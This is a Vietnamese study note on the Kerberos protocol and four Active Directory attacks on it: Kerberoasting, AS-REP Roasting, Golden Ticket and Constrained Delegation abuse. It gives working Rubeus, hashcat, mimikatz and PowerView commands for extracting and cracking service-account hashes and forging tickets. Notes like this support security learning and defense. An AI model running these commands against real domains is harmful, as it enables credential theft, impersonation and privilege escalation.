# Kerberos
## Lý thuyết
Kerberos là giao thức xác thực mạng dựa trên vé (ticket-based), hoạt động theo mô hình Client-Server và sử dụng bên thứ ba tin cậy (Key Distribution Center - KDC) để chứng thực danh tính mà không truyền mật khẩu qua đường truyền.

### Các thành phần cốt lõi

- Client / Principal: Người dùng hoặc dịch vụ cần xác thực.

- KDC (Key Distribution Center): Thường nằm trên Domain Controller (DC), gồm hai dịch vụ:

    - Authentication Server (AS): Xác minh danh tính người dùng ban đầu và cấp TGT.

    - Ticket Granting Server (TGS): Nhận TGT hợp lệ và cấp Ticket cho dịch vụ cụ thể (Service Ticket / TGS).

- Target Server / Service: Máy chủ chứa tài nguyên mà client muốn truy cập (file share, web, database...).

### Cơ chế hoạt động
Pha 1: Lấy vé TGT (Authentication Service Exchange)

1. `KRB_AS_REQ`: Client gửi yêu cầu kèm timestamp được mã hóa bằng password hash của domain user (Pre-Authentication).

2. `KRB_AS_REP`: KDC giải mã timestamp để xác thực mật khẩu. KDC trả về:

    - TGT (Ticket Granting Ticket): Được mã hóa bằng secret key của tài khoản `krbtgt`.

    - Logon Session Key: Mã hóa bằng password hash của client.

Pha 2: Lấy vé dịch vụ (Ticket-Granting Service Exchange)

3. `KRB_TGS_REQ`: Client gửi TGT + Authenticator (mã hóa bằng Logon Session Key) + tên SPN (Service Principal Name) muốn truy cập.

4. `KRB_TGS_REP`: KDC giải mã TGT bằng `krbtgt` key, xác thực authenticator, rồi trả về:

    - TGS Ticket (Service Ticket): Được mã hóa bằng password hash của tài khoản chạy dịch vụ đó.

    - Service Session Key: Mã hóa bằng Logon Session Key.

Pha 3: Xác thực với Dịch vụ (Client/Server Exchange)

5. `KRB_AP_REQ`: Client gửi Service Ticket + Authenticator mới (mã hóa bằng Service Session Key) đến máy chủ dịch vụ.

6. `KRB_AP_REP` (Tùy chọn): Server giải mã ticket bằng key của chính nó, xác nhận client, và có thể phản hồi lại để thực hiện xác thực hai chiều (Mutual Authentication).

## Các kỹ thuật tấn công Kerberos
### Kerberoasting
Từ một tài khoản Domain User bất kỳ bị chiếm quyền, kẻ tấn công truy vấn Active Directory để liệt kê các tài khoản dịch vụ có gán SPN. Kẻ tấn công sau đó gửi yêu cầu `TGS-REQ` lên KDC để xin vé dịch vụ. Gói tin `TGS-REP` trả về chứa vé dịch vụ có phần dữ liệu được mã hóa bằng hash mật khẩu của tài khoản dịch vụ đó. Kẻ tấn công trích xuất bản mã này và thực hiện offline cracking.

>[!Note] 
> SPN (Service Principal Name) là một định danh duy nhất dùng để liên kết một dịch vụ mạng với một tài khoản chịu trách nhiệm chạy dịch vụ đó.

Sử dụng công cụ `Rebeus.exe` để lấy hash mật khẩu của các tài khoản dịch vụ từ `TGS-REP` 
``` bash
.\Rubeus.exe kerberoast /outfile:[hash_file.txt]
```

Sử dụng `hashcat` để crack
``` bash
hashcat -m 13100 -a 0 [hash_file.txt] [rockyou.txt] --outfile [output.txt] --force
```

### AS-REP Roasting
Kẻ tấn công xác định các tài khoản người dùng đã bị tắt tính năng Kerberos Pre-Authentication (`DONT_REQ_PREAUTH`). Sau đó, kẻ tấn công mạo danh các tài khoản này để gửi trực tiếp yêu cầu `AS-REQ` lên KDC (không cần quyền đăng nhập trước). KDC bỏ qua bước xác thực trước và trả về gói tin `AS-REP`, trong đó phần dữ liệu phản hồi được mã hóa bằng khóa dẫn xuất từ mật khẩu của tài khoản mục tiêu. Kẻ tấn công lưu lại phần mã hóa này để thực hiện offline cracking.

Sử dụng công cụ `Rebeus.exe` để lấy hash mật khẩu của các tài khoản không xác thực từ `AS-REP`
``` bash
.\Rubeus.exe asreproast /outfile:[hash_file.txt]
```

Thêm `23$` vào sau `$krb5asrep$` và sử dụng `hashcat` để crack
``` bash
sudo hashcat -m 18200 -a 0  [hash_file.txt] [rockyou.txt] --outfile [output.txt] --force
```

### Golden ticket
Kẻ tấn công khi có quyền hạn admin hoặc tài khoản có quyền DCSync, kẻ tấn công có thể trích xuất NTLM hash của tài khoản `krbtgt` từ đó có thể tạo vé TGT giả mạo tài khoản tùy ý nhằm leo thang đặc quyền hoặc duy trì

Sử dụng `mimikatz` để tạo golden ticket
``` bash
kerberos::golden /domain:[domain_name] /sid:[domain_sid] /rc4:[password_hash] /user:[username] /id:[relative_sid] /renewmax:[max_renew_days] /endin:[expire_day] /ptt
```

### Kerberos Constrained Delegation
Tính năng cho phép máy chủ/dịch vụ được ủy quyền có thể lấy danh tính người dùng để lấy dữ liệu từ máy chủ/dịch vụ khác. Tính năng này có thể bị lợi dụng khi kẻ tấn công chiếm được máy cung cấp dịch vụ, từ đó có thể leo thang đặc quyền bằng cách cấp vé giả mạo.

Có thể sử dụng hàm `Get-NetUser` từ `PowerView` để liệt kê user được ủy quyền trong domain
``` powershell
Get-Content .\PowerView-main.ps1 -Raw | Invoke-Expression
Get-NetUser -TrustedToAuth
```

Tử thông tin thu thập được, mật khẩu của user đó (có thể lấy thông qua Kerberoasting), sử dụng `Rebeus` để cấp vé giả mạo
```bash
.\Rubeus.exe s4u /user:[username_service] /rc4:[password_hash] /domain:[domain_name] /impersonateuser:[impersonate_username] /msdsspn:[delegation_service] /dc:[domain_controller] /ptt
```